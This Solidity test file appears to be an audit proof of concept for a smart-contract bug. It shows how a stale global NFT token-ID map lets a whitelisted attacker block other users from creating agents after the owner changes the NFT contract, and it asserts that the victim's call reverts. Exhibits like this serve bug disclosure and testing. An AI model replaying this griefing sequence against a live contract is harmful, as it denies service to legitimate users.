// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L00b1_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("dos_blocked", 1);

        MockERC721 oldNft = new MockERC721();
        MockERC721 newNft = new MockERC721();
        address alice = address(0xA11CE1);
        address carol = address(0xCA201);
        address bob = address(0xB0B);

        _attacker(alice);

        // Owner configures the original NFT contract and whitelists users.
        blueprint.setNFTContractAddress(address(oldNft));
        blueprint.addWhitelistAddress(alice);
        blueprint.addWhitelistAddress(carol);
        blueprint.addWhitelistAddress(bob);

        oldNft.mint(alice, 4);
        oldNft.mint(carol, 5);

        // Before probe: Carol (ordinary whitelisted user) creates an agent with tokenId 5.
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(1)), "proposal", address(0), "url", uint256(5)
        );
        vm.startPrank(carol);
        bool okBefore = _probe("whitelistCreateAgent", address(blueprint), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "before probe failed");

        // Alice (attacker) consumes tokenId 4 on the OLD NFT contract, marking nftTokenIdMap[4] = Pickup.
        vm.startPrank(alice);
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(2)), "proposal", address(0), "url", 4);
        vm.stopPrank();

        // Owner switches the payment NFT contract to a brand new contract.
        blueprint.setNFTContractAddress(address(newNft));

        // Bob legitimately owns tokenId 4 on the NEW NFT contract and has never used it.
        newNft.mint(bob, 4);

        // After probe: Bob (ordinary whitelisted user) owns tokenId 4 on the new contract,
        // but the global nftTokenIdMap still marks tokenId 4 as Pickup from the old contract.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            bytes32(uint256(3)), "proposal", address(0), "url", uint256(4)
        );
        vm.startPrank(bob);
        bool okAfter = _probe("whitelistCreateAgent", address(blueprint), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "after probe should revert");

        // Confirm the fresh legitimate operation is blocked by the stale global tokenId map.
        vm.startPrank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithWhitelistUsers(bytes32(uint256(4)), "proposal", address(0), "url", 4);
        vm.stopPrank();
    }
}
